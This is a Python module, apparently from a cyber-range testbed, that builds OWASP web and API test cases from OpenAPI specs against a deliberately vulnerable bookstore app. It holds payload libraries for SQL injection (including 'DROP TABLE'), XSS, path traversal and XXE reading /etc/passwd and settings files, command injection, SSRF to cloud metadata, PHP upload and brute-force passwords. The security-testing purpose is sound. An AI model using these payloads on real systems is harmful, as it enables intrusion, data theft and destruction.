"""OpenAPI Dynamic Security Test Synthesizer (Sprint 2 / Cyber Range Target-Agnostic).

Parses OpenAPI 3.0 / Swagger attack surfaces or ReconReports to dynamically synthesize
standard OWASP Web & API Top 10 security test cases for the Cyber Range testbed.
Eliminates static path hardcoding by deriving parameter bindings, HTTP verbs, and
request types directly from the target OpenAPI specification.
"""

from __future__ import annotations

import json
import logging
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any

logger = logging.getLogger("attack_lab.synthesizer")

# Default baseline payloads for standard vulnerability families in the Cyber Range
CANONICAL_FAMILY_PAYLOADS: dict[str, dict[str, Any]] = {
    "SQL_INJECTION": {
        "query": "python' UNION SELECT id, username, email, password FROM auth_user --",
        "json": "admin' OR '1'='1",
        "keywords": ["title", "author", "id", "book", "results", "token", "access_token"],
        "campaign": "sqli",
    },
    "AUTH_BYPASS": {
        "json": "admin' OR '1'='1",
        "keywords": ["token", "access_token", "login successful", "welcome"],
        "campaign": "sqli",
        "canonical_family": "SQL_INJECTION",
    },
    "XSS": {
        "json": "<script>alert('PBL6_XSS')</script>",
        "query": "<script>alert('PBL6_XSS')</script>",
        "keywords": ["review", "id", "created", "comment"],
        "campaign": "xss",
    },
    "PATH_TRAVERSAL": {
        "query": "../../bookstore/settings/base.py",
        "path": "../../bookstore/settings/base.py",
        "keywords": ["SECRET_KEY", "root:", "settings", "DEBUG"],
        "campaign": "traversal",
    },
    "COMMAND_INJECTION": {
        "json": "127.0.0.1; whoami",
        "query": "127.0.0.1; whoami",
        "keywords": ["root", "bytes from", "PING", "ttl"],
        "campaign": "cmd",
    },
    "SSRF": {
        "query": "http://169.254.169.254/latest/meta-data/",
        "json": "http://169.254.169.254/latest/meta-data/",
        "keywords": ["ami-id", "meta-data", "fetched_url", "status", "success"],
        "campaign": "ssrf",
    },
    "BOLA_IDOR": {
        "path": 1,
        "json": {"status": "cancelled", "shipping_address": "Hacked Address 404"},
        "keywords": ["order", "order_id", "status", "customer", "total_amount"],
        "campaign": "bola",
    },
    "MASS_ASSIGNMENT": {
        "json": "admin",
        "keywords": ["is_staff", "is_superuser", "role", "escalated", "admin"],
        "campaign": "mass_assignment",
    },
    "EXCESSIVE_DATA_EXPOSURE": {
        "query": "",
        "keywords": ["password_hash", "pbkdf2", "hash", "users", "admin"],
        "campaign": "data_exposure",
    },
    "SSTI": {
        "query": "{{7*7}}",
        "json": "{{7*7}}",
        "keywords": ["49", "template", "rendered"],
        "campaign": "ssti",
    },
    "XXE": {
        "query": '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><r>&xxe;</r>',
        "json": '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><r>&xxe;</r>',
        "xml": '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><r>&xxe;</r>',
        "keywords": ["root:", "SECRET_KEY", "settings"],
        "campaign": "xxe",
    },
    "FILE_UPLOAD": {
        "query": "pbl6_shell.php",
        "json": "pbl6_shell.php",
        "keywords": ["PBL6_UPLOAD", "uploaded", "success"],
        "campaign": "upload",
        # Nội dung file đính kèm (đi theo case qua extra key "upload_content").
        "upload_content": '<?php echo "PBL6_UPLOAD"; ?>',
        "upload_content_type": "application/octet-stream",
    },
    "BRUTE_FORCE": {
        "json": "password123",
        "query": "password123",
        "keywords": ["token", "access_token", "login successful", "welcome"],
        "campaign": "brute",
    },
}

# Thư viện payload: nhiều biến thể cho mỗi họ (theo request_type). Biến thể
# đầu tiên của mỗi họ luôn là baseline trong CANONICAL_FAMILY_PAYLOADS để
# hành vi mặc định (payload_variants=1) không đổi. Synthesizer phát thêm case
# cho từng biến thể khi chạy với payload_variants > 1.
PAYLOAD_LIBRARY: dict[str, dict[str, list[str]]] = {
    "SQL_INJECTION": {
        "query": [
            "python' UNION SELECT id, username, email, password FROM auth_user --",
            "' OR '1'='1' --",
            "1' AND SLEEP(2) --",
            "' UNION SELECT NULL, NULL, NULL --",
        ],
        "json": [
            "admin' OR '1'='1",
            "' OR 1=1 --",
            "1'; DROP TABLE users; --",
        ],
    },
    "XSS": {
        "query": [
            "<script>alert('PBL6_XSS')</script>",
            "<img src=x onerror=alert('PBL6_XSS')>",
            "<svg onload=alert('PBL6_XSS')>",
        ],
        "json": [
            "<script>alert('PBL6_XSS')</script>",
            "<img src=x onerror=alert('PBL6_XSS')>",
            "<svg onload=alert('PBL6_XSS')>",
        ],
    },
    "PATH_TRAVERSAL": {
        "query": [
            "../../bookstore/settings/base.py",
            "../../../etc/passwd",
            "..;/..;/etc/passwd",
        ],
        "path": [
            "../../bookstore/settings/base.py",
            "../../../etc/passwd",
            "..;/..;/etc/passwd",
        ],
    },
    "COMMAND_INJECTION": {
        "query": [
            "127.0.0.1; whoami",
            "127.0.0.1 && id",
            "127.0.0.1 | cat /etc/passwd",
        ],
        "json": [
            "127.0.0.1; whoami",
            "127.0.0.1 && id",
            "127.0.0.1 | cat /etc/passwd",
        ],
    },
    "SSRF": {
        "query": [
            "http://169.254.169.254/latest/meta-data/",
            "http://127.0.0.1:5000/api/v1/",
            "http://localhost:8000/api/v1/",
        ],
        "json": [
            "http://169.254.169.254/latest/meta-data/",
            "http://127.0.0.1:5000/api/v1/",
            "http://localhost:8000/api/v1/",
        ],
    },
    "SSTI": {
        "query": ["{{7*7}}", "${7*7}", "{{7+7+7+7+7+7+7}}"],
        "json": ["{{7*7}}", "${7*7}", "{{7+7+7+7+7+7+7}}"],
    },
    "XXE": {
        "query": [
            '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><r>&xxe;</r>',
            '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/hostname">]><r>&xxe;</r>',
        ],
        "json": [
            '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><r>&xxe;</r>',
            '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/hostname">]><r>&xxe;</r>',
        ],
        "xml": [
            '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><r>&xxe;</r>',
            '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/hostname">]><r>&xxe;</r>',
        ],
    },
    "FILE_UPLOAD": {
        "query": ["pbl6_shell.php", "pbl6_shell.php.jpg", "pbl6_shell.PHP"],
        "json": ["pbl6_shell.php", "pbl6_shell.php.jpg", "pbl6_shell.PHP"],
        "multipart": ["pbl6_shell.php", "pbl6_shell.php.jpg", "pbl6_shell.PHP"],
    },
    "BRUTE_FORCE": {
        "json": ["password123", "admin123", "123456"],
        "query": ["password123", "admin123", "123456"],
    },
}


def get_payload_variants(family: str, request_type: str) -> list[str]:
    """Các biến thể payload của một họ (hỗ trợ fallback cho form / multipart-form)."""
    fam_key = (family or "").upper()
    lib_entry = PAYLOAD_LIBRARY.get(fam_key, {})
    candidate_types = [request_type]
    if request_type in ("form", "multipart-form"):
        candidate_types.extend(["json", "query"])

    for rtype in candidate_types:
        variants = lib_entry.get(rtype)
        if variants:
            return list(variants)

    cfg = CANONICAL_FAMILY_PAYLOADS.get(fam_key, {})
    for rtype in candidate_types:
        baseline = cfg.get(rtype)
        if baseline is not None:
            return [str(baseline)]
    return []

# Fallback test cases if OpenAPI spec is unavailable
FALLBACK_TEST_CASES: list[dict[str, Any]] = [
    {
        "endpoint": "/api/v1/vulnerable/books/search/",
        "method": "GET",
        "family": "SQL_INJECTION",
        "campaign": "sqli",
        "param_name": "q",
        "request_type": "query",
        "baseline_payload": "python' UNION SELECT id, username, email, password FROM auth_user --",
        "extra_fields": {},
        "bypass_keywords": ["title", "author", "id", "book", "results"],
    },
    {
        "endpoint": "/api/v1/vulnerable/auth/login/",
        "method": "POST",
        "family": "SQL_INJECTION",
        "campaign": "sqli",
        "param_name": "username",
        "request_type": "json",
        "baseline_payload": "admin' OR '1'='1",
        "extra_fields": {"password": "password123"},
        "bypass_keywords": ["token", "access_token", "login successful", "welcome"],
    },
    {
        "endpoint": "/api/v1/vulnerable/reviews/",
        "method": "POST",
        "family": "XSS",
        "campaign": "xss",
        "param_name": "comment",
        "request_type": "json",
        "baseline_payload": "<script>alert('PBL6_XSS')</script>",
        "extra_fields": {"book_id": 1, "author": "Attacker"},
        "bypass_keywords": ["review", "id", "created", "comment"],
    },
    {
        "endpoint": "/api/v1/vulnerable/files/download/",
        "method": "GET",
        "family": "PATH_TRAVERSAL",
        "campaign": "traversal",
        "param_name": "file",
        "request_type": "query",
        "baseline_payload": "../../bookstore/settings/base.py",
        "extra_fields": {},
        "bypass_keywords": ["SECRET_KEY", "root:", "settings", "DEBUG"],
    },
    {
        "endpoint": "/api/v1/vulnerable/admin/ping/",
        "method": "POST",
        "family": "COMMAND_INJECTION",
        "campaign": "cmd",
        "param_name": "host",
        "request_type": "json",
        "baseline_payload": "127.0.0.1; whoami",
        "extra_fields": {},
        "bypass_keywords": ["root", "bytes from", "PING", "ttl"],
    },
    {
        "endpoint": "/api/v1/vulnerable/books/fetch-cover/",
        "method": "GET",
        "family": "SSRF",
        "campaign": "ssrf",
        "param_name": "url",
        "request_type": "query",
        "baseline_payload": "http://169.254.169.254/latest/meta-data/",
        "extra_fields": {},
        "bypass_keywords": ["ami-id", "meta-data", "status", "success", "fetched_url"],
    },
    {
        "endpoint": "/api/v1/vulnerable/orders/{order_id}/",
        "method": "GET",
        "family": "BOLA_IDOR",
        "campaign": "bola",
        "param_name": "order_id",
        "request_type": "path",
        "baseline_payload": "1",
        "extra_fields": {},
        "bypass_keywords": ["order", "order_id", "total_amount"],
    },
    {
        "endpoint": "/api/v1/vulnerable/users/profile/update/",
        "method": "POST",
        "family": "MASS_ASSIGNMENT",
        "campaign": "mass_assignment",
        "param_name": "role",
        "request_type": "json",
        "baseline_payload": "admin",
        "extra_fields": {"user_id": 1, "is_staff": True, "is_superuser": True},
        "bypass_keywords": ["is_staff", "role", "admin"],
    },
    {
        "endpoint": "/api/v1/vulnerable/books/search/",
        "method": "GET",
        "family": "SSTI",
        "campaign": "ssti",
        "param_name": "q",
        "request_type": "query",
        "baseline_payload": "{{7*7}}",
        "extra_fields": {},
        "bypass_keywords": ["49", "template", "rendered"],
    },
    {
        "endpoint": "/api/v1/vulnerable/books/search/",
        "method": "POST",
        "family": "XXE",
        "campaign": "xxe",
        "param_name": "data",
        "request_type": "json",
        "baseline_payload": '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><r>&xxe;</r>',
        "extra_fields": {},
        "bypass_keywords": ["root:", "SECRET_KEY", "settings"],
    },
    {
        "endpoint": "/api/v1/vulnerable/files/upload/",
        "method": "POST",
        "family": "FILE_UPLOAD",
        "campaign": "upload",
        "param_name": "file",
        "request_type": "multipart",
        "baseline_payload": "pbl6_shell.php",
        "extra_fields": {},
        "bypass_keywords": ["PBL6_UPLOAD", "uploaded", "success"],
        "upload_content": '<?php echo "PBL6_UPLOAD"; ?>',
        "upload_content_type": "application/octet-stream",
    },
    {
        "endpoint": "/api/v1/vulnerable/auth/login/",
        "method": "POST",
        "family": "BRUTE_FORCE",
        "campaign": "brute",
        "param_name": "password",
        "request_type": "json",
        "baseline_payload": "password123",
        "extra_fields": {"username": "admin"},
        "bypass_keywords": ["token", "access_token", "login successful", "welcome"],
    },
]


@dataclass
class SynthesizedTestCase:
    """A single synthesized security test case for the Cyber Range testbed."""

    endpoint: str
    method: str
    family: str
    campaign: str
    param_name: str
    request_type: str  # query, json, path, form, multipart, multipart-form, xml, graphql
    baseline_payload: Any
    extra_fields: dict[str, Any] = field(default_factory=dict)
    bypass_keywords: list[str] = field(default_factory=list)
    # File upload: nội dung + content-type của file đính kèm (tên file là
    # baseline_payload). None với mọi họ khác.
    upload_content: str | None = None
    upload_content_type: str = "application/octet-stream"

    def to_dict(self) -> dict[str, Any]:
        return {
            "endpoint": self.endpoint,
            "method": self.method,
            "family": self.family,
            "campaign": self.campaign,
            "param_name": self.param_name,
            "request_type": self.request_type,
            "baseline_payload": self.baseline_payload,
            "extra_fields": self.extra_fields,
            "bypass_keywords": self.bypass_keywords,
            "upload_content": self.upload_content,
            "upload_content_type": self.upload_content_type,
        }


class OpenAPIPayloadSynthesizer:
    """Dynamically parses OpenAPI specs / attack surface to synthesize test fixtures."""

    def __init__(self, attack_surface_source: dict[str, Any] | Path | str | None = None) -> None:
        self.surface_data: dict[str, Any] | None = None
        if attack_surface_source is not None:
            self.load_source(attack_surface_source)
        else:
            self._try_load_default()

    def _try_load_default(self) -> None:
        """Attempts to load from default scenarios/attack_surface.json if present."""
        default_path = Path(__file__).resolve().parent.parent / "scenarios" / "attack_surface.json"
        if default_path.is_file():
            try:
                with open(default_path, "r", encoding="utf-8") as f:
                    self.surface_data = json.load(f)
                logger.info("Loaded default attack surface from %s", default_path)
            except Exception as e:
                logger.warning("Could not load default attack surface: %s", e)

    def load_source(self, source: dict[str, Any] | Path | str) -> None:
        """Loads attack surface data from a dictionary, JSON string, or file path."""
        if isinstance(source, dict):
            self.surface_data = source
        elif isinstance(source, (Path, str)):
            p = Path(source)
            if p.is_file():
                with open(p, "r", encoding="utf-8") as f:
                    self.surface_data = json.load(f)
            else:
                try:
                    self.surface_data = json.loads(str(source))
                except Exception as e:
                    logger.warning("Failed to parse source as JSON: %s", e)
                    self.surface_data = None

    @staticmethod
    def _derive_indicators(ep: dict[str, Any]) -> list[dict[str, Any]]:
        """Suy potential_vulnerabilities cho endpoint trần bằng heuristic recon.

        File surface do người dùng viết thường không có trường này; nếu bỏ
        qua thì synthesizer sinh 0 case và rơi về FALLBACK_TEST_CASES — mọi
        endpoint trong file đều không bao giờ được test đúng (lỗi XXE đợt 2:
        POST /xml/ có body application/xml nhưng không có case nào). Dùng
        đúng bộ đánh giá của APIReconAgent (như crawler vẫn làm) nên kết quả
        khớp với luồng recon. Chỉ gọi khi endpoint chưa có indicator sẵn.
        """
        try:
            from .recon import APIReconAgent, ParameterSpec, RequestBodyField, RequestBodySpec
        except Exception:
            return []
        try:
            params: list[Any] = []
            for p in ep.get("parameters") or []:
                if not isinstance(p, dict) or not p.get("name"):
                    continue
                schema = p.get("schema") or {}
                params.append(
                    ParameterSpec(
                        name=str(p["name"]),
                        location=str(p.get("location") or p.get("in") or "query"),
                        param_type=str(schema.get("type") or p.get("param_type") or "string"),
                    )
                )
            req_body = None
            raw_body = ep.get("request_body") or {}
            if isinstance(raw_body, dict) and raw_body:
                fields = [
                    RequestBodyField(
                        name=str(f.get("name", "")),
                        field_type=str(f.get("field_type") or "string"),
                    )
                    for f in raw_body.get("fields") or []
                    if isinstance(f, dict) and f.get("name")
                ]
                req_body = RequestBodySpec(
                    content_type=str(raw_body.get("content_type") or "application/json"),
                    required=bool(raw_body.get("required", False)),
                    fields=fields,
                )
            agent = APIReconAgent(target_base_url="http://localhost")
            indicators = agent._evaluate_vulnerability_indicators(
                path=str(ep.get("path", "")),
                method=str(ep.get("method", "GET")).upper(),
                summary=str(ep.get("summary", "")),
                description=str(ep.get("description", "")),
                parameters=params,
                request_body=req_body,
            )
            return [
                {"vuln_type": ind.vuln_type, "target_params": list(ind.target_params)}
                for ind in indicators
            ]
        except Exception as exc:  # noqa: BLE001 - suy indicator lỗi thì bỏ qua
            logger.warning("Không suy được indicator cho %s: %s", ep.get("path"), exc)
            return []

    def synthesize_test_cases(self, campaign: str = "all", payload_variants: int = 1) -> list[dict[str, Any]]:
        """Synthesizes structured security test cases based on the loaded OpenAPI surface.

        payload_variants: số biến thể payload tối đa cho mỗi (endpoint, param,
        family) lấy từ PAYLOAD_LIBRARY (1 = chỉ baseline, hành vi cũ).
        """
        if not self.surface_data or "endpoints" not in self.surface_data:
            logger.info("No attack surface loaded; falling back to standard test cases.")
            return self._filter_campaign(FALLBACK_TEST_CASES, campaign)

        cases: list[dict[str, Any]] = []
        endpoints = self.surface_data.get("endpoints", [])
        max_variants = max(1, int(payload_variants or 1))

        for ep in endpoints:
            path: str = ep.get("path", "")
            method: str = ep.get("method", "GET").upper()
            pot_vulns = ep.get("potential_vulnerabilities", [])
            params = ep.get("parameters", [])
            req_body = ep.get("request_body") or {}
            body_fields = req_body.get("fields", [])

            # Endpoint trần (không có potential_vulnerabilities): tự suy
            # indicator bằng heuristic recon thay vì sinh 0 case rồi rơi
            # về fallback (lỗi XXE đợt 2).
            if not pot_vulns:
                pot_vulns = self._derive_indicators(ep)

            # 1. Process explicit potential vulnerabilities
            for vuln in pot_vulns:
                vuln_type = vuln.get("vuln_type", "GENERAL").upper()
                target_params = vuln.get("target_params", [])
                primary_param = target_params[0] if target_params else ""

                cfg = CANONICAL_FAMILY_PAYLOADS.get(vuln_type)
                if not cfg:
                    continue

                canonical_family = cfg.get("canonical_family", vuln_type)
                cmp_name = cfg.get("campaign", "misc")
                keywords = list(cfg.get("keywords", []))

                # Determine request type and payload
                req_type = "query"
                baseline = cfg.get("query")
                extra: dict[str, Any] = {}

                # File upload: multipart — baseline là TÊN file, nội dung file
                # đi theo case (upload_content), request builder đóng gói
                # thành files={param: (filename, content, content_type)}.
                path_param_names = {p.get("name") for p in params if p.get("location") == "path"}
                has_non_path_params = bool(body_fields or any(p.get("location") != "path" for p in params))
                if vuln_type == "FILE_UPLOAD":
                    req_type = "multipart"
                    baseline = str(cfg.get("json") or "pbl6_shell.php")
                    # target_params của recon cho multipart là
                    # ["multipart/form-data"] (mô tả content-type, không
                    # phải tên field) nên luôn lấy tên field file thật từ
                    # body_fields; ưu tiên tên gợi ý file, còn lại lấy
                    # field đầu tiên.
                    file_field = next(
                        (
                            bf.get("name")
                            for bf in body_fields
                            if bf.get("name")
                            and bf.get("name", "").lower()
                            in ("file", "upload", "attachment", "document", "image", "avatar", "file_upload")
                        ),
                        None,
                    ) or next((bf.get("name") for bf in body_fields if bf.get("name")), None)
                    if file_field:
                        primary_param = file_field
                    elif not primary_param or "/" in primary_param:
                        primary_param = "file"
                    # Các field còn lại của form đi kèm như extra (trừ field file).
                    for bf in body_fields:
                        bname = bf.get("name")
                        if bname and bname != primary_param:
                            ex = bf.get("example")
                            extra[bname] = ex if ex is not None else "test"
                # Check if target is a path parameter (e.g. {order_id}); do not hijack query/body targets
                elif (
                    "{" in path
                    and "}" in path
                    and path_param_names
                    and (
                        vuln_type == "BOLA_IDOR"
                        or (primary_param and primary_param in path_param_names)
                        or not has_non_path_params
                    )
                ):
                    req_type = "path"
                    baseline = str(cfg.get("path", "1"))
                    if not primary_param:
                        path_p = [p for p in params if p.get("location") == "path"]
                        primary_param = path_p[0].get("name", "id") if path_p else "id"

                # Multipart tổng quát (không phải upload file): endpoint khai
                # content-type multipart/form-data nhưng vuln không phải
                # FILE_UPLOAD — payload là giá trị 1 field thường, gửi dạng
                # multipart (request_type "multipart-form", khác "multipart"
                # là upload file: payload = tên file, upload_content = thân file).
                elif "multipart" in (req_body.get("content_type") or "").lower():
                    req_type = "multipart-form"
                    baseline = cfg.get("json") or cfg.get("query")
                    if not primary_param and body_fields:
                        primary_param = body_fields[0].get("name", "")
                    # Các field bắt buộc đi kèm vào extra (như nhánh
                    # FILE_UPLOAD / json / form) để backend khỏi trả 400.
                    for bf in body_fields:
                        bname = bf.get("name")
                        if bname and bname != primary_param:
                            ex = bf.get("example")
                            if ex is not None:
                                extra[bname] = ex
                            elif bf.get("field_type") == "integer":
                                extra[bname] = 1
                            elif bf.get("field_type") == "boolean":
                                extra[bname] = True
                            else:
                                extra[bname] = "user@example.com" if "mail" in bname.lower() else "test"

                # XML body (XXE): payload là toàn bộ body XML thô, gửi với
                # Content-Type: application/xml — không đóng gói JSON (lỗi
                # đợt 2: payload XXE bị gửi dạng {"data": "<xml...>"}).
                elif vuln_type == "XXE" and "xml" in (req_body.get("content_type") or "").lower():
                    req_type = "xml"
                    baseline = cfg.get("xml") or cfg.get("query")
                    if not primary_param and body_fields:
                        primary_param = body_fields[0].get("name", "")
                    if not primary_param:
                        # Endpoint XML thô không khai fields (rất phổ biến):
                        # không có tên field thật thì dùng tên giữ chỗ để
                        # case không bị lọc bỏ ở `if primary_param:` dưới.
                        primary_param = "xml_body"

                # Check if target is in request body (form-urlencoded from crawled HTML or JSON from OpenAPI)
                elif method in ("POST", "PUT", "PATCH") and (body_fields or vuln_type == "MASS_ASSIGNMENT"):
                    req_type = "form" if req_body.get("content_type") == "application/x-www-form-urlencoded" else "json"
                    baseline = cfg.get("json")

                    if vuln_type == "MASS_ASSIGNMENT":
                        # OWASP API3 Mass Assignment: prefer privileged field or inject undocumented role/is_admin
                        priv_candidates = ("role", "user_role", "is_admin", "is_superuser", "is_staff", "permissions")
                        matched_priv = next(
                            (tp for tp in target_params if tp.lower() in priv_candidates),
                            None,
                        )
                        primary_param = matched_priv or "role"
                        extra["is_admin"] = True
                    elif not primary_param and body_fields:
                        primary_param = body_fields[0].get("name", "")

                    # Construct extra non-target fields from schema examples
                    for bf in body_fields:
                        bname = bf.get("name")
                        if bname and bname != primary_param:
                            ex = bf.get("example")
                            if ex is not None:
                                extra[bname] = ex
                            elif bf.get("field_type") == "integer":
                                extra[bname] = 1
                            elif bf.get("field_type") == "boolean":
                                extra[bname] = True
                            else:
                                extra[bname] = "user@example.com" if "mail" in bname.lower() else "test"

                # Otherwise default to query param
                else:
                    req_type = "query"
                    baseline = cfg.get("query")
                    if not primary_param and params:
                        query_p = [p for p in params if p.get("location") == "query"]
                        if query_p:
                            primary_param = query_p[0].get("name", "q")

                if primary_param:
                    # Một case cho mỗi biến thể payload (mặc định 1 = baseline).
                    variants = get_payload_variants(canonical_family, req_type)[:max_variants]
                    if not variants and baseline is not None:
                        variants = [str(baseline)]
                    upload_content = cfg.get("upload_content") if vuln_type == "FILE_UPLOAD" else None
                    upload_ctype = str(cfg.get("upload_content_type") or "application/octet-stream")
                    for variant in variants:
                        cases.append(
                            SynthesizedTestCase(
                                endpoint=path,
                                method=method,
                                family=canonical_family,
                                campaign=cmp_name,
                                param_name=primary_param,
                                request_type=req_type,
                                baseline_payload=variant,
                                extra_fields={**(ep.get("hidden_fields") or {}), **extra},
                                bypass_keywords=keywords,
                                upload_content=upload_content,
                                upload_content_type=upload_ctype,
                            ).to_dict()
                        )

            # GraphQL: endpoint /graphql (POST) — thêm case introspection
            # gửi {"query": "{ __schema ... }"} qua request_type "graphql"
            # (transport mới đợt 2.5). Injection qua argument GraphQL cần
            # build câu query theo schema nên chưa làm ở đợt này.
            if "graphql" in path.lower() and method == "POST":
                _gql_cfg = CANONICAL_FAMILY_PAYLOADS["EXCESSIVE_DATA_EXPOSURE"]
                cases.append(
                    SynthesizedTestCase(
                        endpoint=path,
                        method=method,
                        family="EXCESSIVE_DATA_EXPOSURE",
                        campaign=_gql_cfg["campaign"],
                        param_name="query",
                        request_type="graphql",
                        baseline_payload="{ __schema { queryType { name } } }",
                        extra_fields={},
                        bypass_keywords=["__schema", "queryType"],
                    ).to_dict()
                )

            # 2. Process implicit endpoints (e.g. user directory list)
            if not pot_vulns and ep.get("primary_category") == "INFORMATIONAL":
                if "list" in path or "users" in path:
                    cfg = CANONICAL_FAMILY_PAYLOADS["EXCESSIVE_DATA_EXPOSURE"]
                    cases.append(
                        SynthesizedTestCase(
                            endpoint=path,
                            method=method,
                            family="EXCESSIVE_DATA_EXPOSURE",
                            campaign=cfg["campaign"],
                            param_name="",
                            request_type="query",
                            baseline_payload="",
                            extra_fields={},
                            bypass_keywords=list(cfg["keywords"]),
                        ).to_dict()
                    )

        # Deduplicate cases by (endpoint, method, family, param_name, payload)
        seen: set[tuple[str, str, str, str, str]] = set()
        deduped: list[dict[str, Any]] = []
        for c in cases:
            key = (c["endpoint"], c["method"], c["family"], c["param_name"], str(c.get("baseline_payload")))
            if key not in seen:
                seen.add(key)
                deduped.append(c)

        if not deduped:
            return self._filter_campaign(FALLBACK_TEST_CASES, campaign)

        return self._filter_campaign(deduped, campaign)

    @staticmethod
    def _filter_campaign(cases: list[dict[str, Any]], campaign: str) -> list[dict[str, Any]]:
        """Filters test cases by specific campaign name."""
        if not campaign or campaign == "all":
            return cases
        norm_camp = campaign.lower().strip()
        return [c for c in cases if c.get("campaign", "").lower() == norm_camp]
